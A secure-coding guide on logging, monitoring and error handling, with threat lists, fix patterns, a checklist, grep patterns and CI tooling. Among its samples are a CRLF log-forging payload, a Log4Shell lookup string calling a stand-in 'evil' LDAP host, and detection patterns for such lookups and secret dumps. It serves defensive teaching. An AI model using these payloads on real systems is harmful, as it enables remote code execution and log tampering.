# Logging, Monitoring & Error Handling

**When this matters** — Any code that authenticates users, authorizes access, mutates data, handles money/PII, exposes an API, or runs admin/privileged operations. Also any error/exception path that surfaces messages to clients. If a feature can be abused, you need to be able to *see* the abuse and *not leak* internals while doing so.

## Threats
- **Log injection / forging (CWE-117)** — unescaped user input (newlines, ANSI, fake log levels) lets attackers inject fake entries, hide their tracks, or break log parsers/SIEM ingestion.
- **Sensitive data in logs (CWE-532)** — passwords, tokens, session IDs, API keys, PAN/PII, full request bodies, auth headers written to disk/stdout/3rd-party log SaaS. Maps to OWASP Top 10 2021 **A09 Security Logging & Monitoring Failures** and **A02 Cryptographic Failures**.
- **Information exposure via errors (CWE-209 / CWE-211)** — stack traces, SQL text, file paths, framework versions, internal hostnames returned to users; aids recon and enables injection tuning.
- **Insufficient logging & monitoring (A09)** — no audit trail for authn/authz/admin events; breaches go undetected for months; can't do forensics or meet compliance. Renamed in **OWASP Top 10 2025 to A09 Security Logging *and Alerting* Failures** — having logs but no thresholds/alerts is now an explicit failure class.
- **Logged-but-useless events (CWE-223 omission of security-relevant info / CWE-221 information loss)** — the event fires but lacks actor id, source IP, timestamp, or correlation id, so it can't be acted on or tied to other events.
- **Error condition detected but not acted on (CWE-390)** — distinct from fail-open: the code *notices* an error and silently swallows it (`catch(e){}`, `except: pass`), leaving attacks and failures with no trace.
- **Cleartext / unprotected log transport & storage (CWE-319 / CWE-552)** — logs shipped over plaintext syslog, or written world-readable / inside the web root, are interceptable and an exfil/secondary-breach surface.
- **Prompt/response logging in LLM-AI apps** — logging full prompts and model outputs captures user PII, pasted secrets, and API keys; treat AI I/O as sensitive data subject to the same redaction rules as request bodies.
- **Mobile local log leakage** — tokens/PII written to `logcat` (Android) / `NSLog`/`os_log` (iOS) are readable by other apps or in device backups; never log secrets to platform device logs.
- **Log tampering / repudiation (CWE-778 missing logging, CWE-117)** — attacker or insider edits/deletes logs; no integrity controls means audit trail is inadmissible.
- **Fail-open on error (CWE-636 / CWE-755 improper exception handling)** — a thrown exception in an auth/authz check is swallowed and treated as "allow"; broken token validation returns `true`.
- **Log forwarding / SSRF & deserialization in log pipelines** — e.g. Log4Shell (CWE-917 expression/lookup injection): logging untrusted data triggered remote code execution. Treat log strings as untrusted data, not commands.
- **Excessive retention / over-collection** — logs become a PII liability under GDPR/CCPA; long retention widens breach blast radius. Conversely, too-short retention destroys forensic capability.
- **Logging side channels** — verbose timing/error differences reveal whether a user exists, whether a password vs MFA failed (account enumeration).
- **DoS via log volume** — unbounded logging of attacker-controlled events fills disk / blows up SIEM cost.

## Real-world incidents
- **Log4Shell — Apache Log4j 2 (CVE-2021-44228, disclosed 9 Dec 2021, CVSS 10.0)** — the logging library itself evaluated `${jndi:ldap://...}` lookup expressions inside logged strings, so an attacker who got a malicious string into any logged field (e.g. a `User-Agent` header) achieved unauthenticated RCE; the canonical proof that logging untrusted input without neutralization (CWE-117/CWE-917) is catastrophic. https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- **Twitter & GitHub plaintext-password logging (May 2018)** — both wrote user passwords to internal logs *before* hashing completed, exposing them in cleartext (Twitter ~330M users) and forcing password resets — textbook CWE-532 "secrets logged before redaction." https://www.bleepingcomputer.com/news/security/github-accidentally-recorded-some-plaintext-passwords-in-its-internal-logs/

## Secure defaults
- **Log security events explicitly.** At minimum: login success/failure, logout, MFA challenges, password/email change, token issue/revoke, access-control denials, privilege changes, admin actions, input-validation failures, and unexpected exceptions. (OWASP ASVS V7, NIST SP 800-92.)
- **For each event capture:** timestamp (UTC, ISO-8601), event type/outcome, actor identity (user id, not just IP), source IP + user-agent, target resource, and a correlation/request id. Make logs answer *who did what to what, when, from where, and did it succeed*.
- **Never log secrets or sensitive data.** No passwords (even wrong ones), session tokens, JWTs, API keys, OAuth codes, CSRF tokens, full card numbers, CVV, SSNs, auth/`Cookie`/`Authorization` headers, or full request/response bodies on sensitive endpoints. Redact by default; allowlist what's safe to log, don't denylist.
- **Neutralize input before logging.** Strip/encode CR/LF (`\r\n`), control chars, and ANSI escapes from any user-controlled value. Prefer structured logging (JSON key/value) so untrusted data is a *data field*, never part of the message grammar.
- **Errors to users must be generic.** Return a stable error code + correlation id; log the full detail server-side keyed by that id. Never return stack traces, SQL, ORM errors, file paths, framework/version banners, or internal IPs.
- **Fail closed.** On any exception in an authentication, authorization, signature/token verification, rate-limit, or payment path: deny/abort. Default decision = `DENY`. Never `catch` and continue as if success.
- **Set the right level.** Security events → dedicated security/audit logger at INFO+; never DEBUG in prod for sensitive flows. Disable verbose framework debug pages (`DEBUG=False`, `app.debug=false`, ASP.NET `customErrors=On`).
- **Protect log integrity.** Append-only, write-once where possible; ship to a separate system the app can't rewrite (central SIEM, WORM bucket, syslog). Restrict file perms (e.g. `0640`, owned by a log user) and keep logs **outside the web root**. Use a dedicated low-privilege log-writer identity (the app's DB account must not be able to `UPDATE`/`DELETE` audit rows). Consider hash-chaining / signing or immutable storage (e.g. S3 Object Lock) for high-assurance audit trails.
- **Ship logs securely and on a synced clock.** Transmit over TLS / syslog-TLS, never cleartext (CWE-319). Run NTP on every host so timestamps across services correlate; record time in UTC.
- **Redact at two layers.** Mask sensitive fields in the logging library (the source) *and* in the pipeline/collector before logs leave the environment (defense-in-depth) — see Tooling.
- **Use correlation IDs.** Generate/propagate a request id (e.g. W3C `traceparent` / `X-Request-ID`) across services and into every log line so a single incident is traceable end-to-end.
- **Alert on signals, not noise.** Wire detections for: spikes in auth failures, authz-denied bursts, new admin grants, impossible-travel logins, input-validation failure floods, 5xx spikes, and logging-disabled events. Route to on-call, not just a dashboard. Manage detections **as code** (e.g. SIEM-agnostic Sigma rules, version-controlled and CI-validated) so they're reviewable and portable.
- **Plant tripwires.** Seed honeytokens / canary credentials and decoy records; any access is high-fidelity evidence of compromise. Also monitor for "logging has stopped" — a silent log source is itself an alertable event.
- **Define retention deliberately.** Set explicit retention per log class (e.g. security/audit 1 yr+, app/debug short), document it, auto-expire, and minimize PII so retention isn't a liability. Align with applicable compliance (PCI-DSS ≥1yr, etc.).
- **Make logging itself robust.** Rate-limit/sample attacker-driven log lines; ensure a logging failure never crashes the request path but is itself alerted on.

## Patterns & anti-patterns

### Log injection / forging
```python
# ❌ user input concatenated into the log line — CRLF lets attacker forge entries
log.info("login failed for user " + username)
# request with username="admin\n2025-01-01 INFO login success for user root"

# ✅ structured logging: untrusted value is a bound field, newlines can't break grammar
log.info("login_failed", extra={"username": username, "src_ip": ip, "req_id": rid})
```
```javascript
// ❌ template-string interpolation of raw input into a text log
logger.info(`search query=${req.query.q}`);

// ✅ structured field; pino/winston serialize/escape it as JSON
logger.info({ event: "search", q: req.query.q, reqId: req.id }, "search executed");
```
If you must produce text logs, sanitize: `value.replace(/[\r\n\t]/g, " ")` and strip ANSI (`\x1b\[[0-9;]*m`).

### Never log secrets
```python
# ❌ dumps the whole payload including password / token
log.debug("auth request: %s", request.json)
log.info("issued token %s", jwt)

# ✅ redact known-sensitive keys; log only non-sensitive metadata
SAFE = {"username", "method", "path"}
log.info("auth_request", extra={k: v for k, v in payload.items() if k in SAFE})
log.info("token_issued", extra={"user_id": uid, "jti": token_id})  # id, not the token
```
```java
// ❌ Log4Shell-class bug: untrusted data interpreted as a lookup expression
logger.info(userAgent);                       // contains ${jndi:ldap://evil/a}
// ✅ pass as a parameter (no message-pattern interpolation) and disable lookups
logger.info("request ua={}", userAgent);      // + log4j >= 2.17, formatMsgNoLookups
```
Add scrubbing at the sink too (regex/processor that masks `password`, `authorization`, `set-cookie`, JWT `eyJ...`, card-like `\d{13,19}`) as defense-in-depth — but the primary control is not logging them at all.

```javascript
// ✅ declare sensitive paths once at logger construction (pino) — masked everywhere
const logger = pino({ redact: ["req.headers.authorization", "*.password", "*.token"] });
// Serilog: Destructure.ByMaskingProperties("Password","Token"); Python: a logging.Filter that masks; log a sha256(sessionId), never the raw session id.
```

### Error hygiene (no internals to users)
```python
# ❌ leaks stack trace, SQL, and table names to the client
@app.errorhandler(Exception)
def err(e): return str(e), 500

# ✅ log detail server-side keyed by id; return opaque message + id to client
@app.errorhandler(Exception)
def err(e):
    rid = g.request_id
    log.exception("unhandled_error", extra={"req_id": rid})  # full trace stays server-side
    return {"error": "internal_error", "request_id": rid}, 500
```
```csharp
// ❌ developer exception page / raw message in production
app.UseDeveloperExceptionPage();
return StatusCode(500, ex.ToString());

// ✅ environment-gated; generic ProblemDetails to caller
if (env.IsDevelopment()) app.UseDeveloperExceptionPage();
else app.UseExceptionHandler("/error");   // returns RFC 7807 ProblemDetails, logs detail
```
Also: set `DEBUG=False` (Django/Flask), `NODE_ENV=production`, ASP.NET `<customErrors mode="On"/>`, and strip `Server`/`X-Powered-By` banners.

### Fail closed
```python
# ❌ exception in token check is swallowed → request proceeds as authenticated
def is_authorized(req):
    try:
        claims = verify_jwt(req.token)
        return claims["role"] == "admin"
    except Exception:
        pass            # falls through... returns None (falsy by luck, or True elsewhere)

# ✅ explicit deny on any failure; default decision is DENY
def is_authorized(req) -> bool:
    try:
        claims = verify_jwt(req.token)
    except Exception:
        log.warning("authz_verify_failed", extra={"req_id": req.id})
        return False    # fail closed
    return claims.get("role") == "admin"
```
```go
// ❌ ignored error → empty claims treated as valid
claims, _ := parseToken(tok)
if claims.Admin { allow() }

// ✅ error path denies
claims, err := parseToken(tok)
if err != nil { log.Warn("token parse failed", "reqId", rid); deny(); return }
if claims.Admin { allow() }
```

### Audit event shape (structured, correlatable)
```json
{"ts":"2026-06-13T10:22:05Z","event":"authz.denied","outcome":"deny",
 "actor":"user_8f2","src_ip":"203.0.113.5","ua":"curl/8.6",
 "resource":"/admin/users/42","action":"DELETE","req_id":"01HF...","trace_id":"abc123"}
```

### Correlation IDs across services
```javascript
// ✅ accept inbound id or mint one, bind it to async context, propagate downstream
app.use((req, res, next) => {
  req.id = req.headers["x-request-id"] || crypto.randomUUID();
  res.setHeader("x-request-id", req.id);
  als.run({ reqId: req.id }, next);   // AsyncLocalStorage → every log line includes reqId
});
// outbound calls: headers["x-request-id"] = als.getStore().reqId
```

## Checklist
- [ ] Authn (login success/failure, logout, MFA), authz denials, password/token/email changes, and all admin/privileged actions are logged.
- [ ] Each security event records UTC timestamp, event type, outcome, actor id, source IP, user-agent, target resource, and correlation id.
- [ ] No secrets/PII in logs: verified no passwords, tokens/JWTs, API keys, session ids, `Authorization`/`Cookie` headers, card data, or full request bodies are logged (allowlist fields).
- [ ] User-controlled values are logged as structured fields (or CRLF/ANSI/control-char sanitized) — no string concatenation into text logs.
- [ ] Logging libs are not vulnerable to expression/lookup injection (e.g. Log4j ≥ 2.17, no message-pattern interpolation of untrusted data).
- [ ] Client-facing errors are generic (code + correlation id); no stack traces, SQL, paths, version banners, or internal IPs leak. Debug mode off in prod.
- [ ] All auth/authz/crypto/payment paths fail closed: exceptions and unknown states default to DENY/abort.
- [ ] Logs are shipped to a separate, append-only/restricted store the app can't rewrite; file perms and integrity (WORM/sign/hash-chain) addressed for audit logs; logs live outside the web root and the app's DB account can't UPDATE/DELETE audit rows.
- [ ] Logs are transmitted over TLS (not cleartext), and hosts are NTP-synced so timestamps correlate across services.
- [ ] LLM/AI prompt+response logging and mobile device logs (logcat/NSLog) are redacted of secrets/PII like any other body.
- [ ] Correlation/trace id is generated at the edge and propagated through all services and log lines.
- [ ] Alerts exist for auth-failure spikes, authz-denied bursts, new admin grants, 5xx spikes, and logging outages — routed to on-call.
- [ ] Retention is defined per log class, auto-expiring, and PII-minimized; meets applicable compliance (e.g. PCI-DSS ≥ 1 yr).
- [ ] Attacker-controllable log lines are rate-limited/sampled; a logging failure cannot crash the request and is itself monitored.

## Red flags to grep for
- Secrets near loggers: `log.*(password|passwd|pwd|secret|token|api[_-]?key|authorization|cookie|ssn|card)` (case-insensitive)
- Whole-object/body dumps: `log.*req\.(body|headers)`, `log.*request\.(json|data|POST)`, `console.log(req`, `print(.*request`, `JSON.stringify(req`
- String-concatenated text logs of input: `log\.(info|debug|warn).*\+`, backtick template logs `logger\..*\$\{`
- Leaking errors to clients: `printStackTrace`, `traceback.format_exc`, `e.getMessage()` in responses, `str(e)`/`ex.ToString()` returned, `res.send(err`, `return.*stack`
- Debug/verbose prod config: `DEBUG\s*=\s*True`, `app.debug`, `UseDeveloperExceptionPage`, `customErrors mode="Off"`, `display_errors\s*=\s*On`, `NODE_ENV` not `production`
- Fail-open patterns: `except.*:\s*pass`, `catch\s*\(.*\)\s*\{\s*\}`, `claims, _ :=`, `rescue.*nil`, `return True` in a `catch`/`except` of a verify/auth function
- Log4Shell-class: `${jndi`, `${env:`, log calls passing raw `User-Agent`/headers as the message pattern; Log4j < 2.17
- Disabled/absent monitoring: `logging.disable`, `logger.setLevel(.*OFF`, no audit logger wired into auth code at all
- ANSI/CRLF not stripped: raw user value flowing into a text logger without `.replace`/encode
- Env/secrets dumped: `log.*process\.env`, `log.*os\.environ`, `print(.*os\.environ`
- Spring/Rails verbose errors: `include-stacktrace:\s*always`, `consider_all_requests_local\s*=\s*true`
- Cleartext/misplaced log sinks: plaintext `syslog` over UDP, log paths under web root (`/var/www`, `public/`, `static/`), world-writable log files
- Raw session id logged instead of a hash: `log.*session[_-]?id` without `sha256`/`hash`

## Tooling & CI checks

- **SAST (PR-blocking):** Semgrep / CodeQL with rules for **CWE-117** log injection, **CWE-532** secrets/PII in logs, and **CWE-209** verbose-error/stack-trace exposure. Java log-forging via Spotbugs + Find-Sec-Bugs; Bandit (Python); gosec (Go).
- **SCA:** Dependabot / Snyk / Trivy / Grype / OWASP Dependency-Check / OSV-Scanner — fail the build on vulnerable logging libs and pin a minimum patched version (e.g. Log4j ≥ 2.17.1).
- **Secret/PII-in-logs scanning:** Gitleaks / TruffleHog over code *and* committed log fixtures; Microsoft Presidio for PII detection/redaction in pipelines.
- **Pipeline redaction:** OpenTelemetry Collector (redaction/transform processors), Fluent Bit / Vector / Logstash / Cribl regex+attribute scrubbing *before* logs leave the environment.
- **SIEM & detection-as-code:** Splunk, Elastic Security / OpenSearch, Microsoft Sentinel, Datadog Cloud SIEM, Wazuh/Graylog (OSS); author detections as **Sigma** rules (sigma-cli / pySigma), version-controlled and lint-validated in CI.
- **Cloud log-coverage posture:** Prowler / Scout Suite / Checkov / OPA to assert CloudTrail (multi-region + log-file validation), GCP Audit Logs, and Azure Activity/Diagnostic logs are enabled, encrypted, and centralized.
- **DAST:** ZAP / Burp to confirm no verbose error or stack-trace leakage from running endpoints.
- **CI assertions:** lint that production config is hardened (`DEBUG=False`, stack traces off, debug logging off); ban raw `console.log`/`print` in prod paths; add a redaction unit test that logs a fake password/token and asserts it is masked, plus a test that auth-failure / access-denied events are actually emitted.
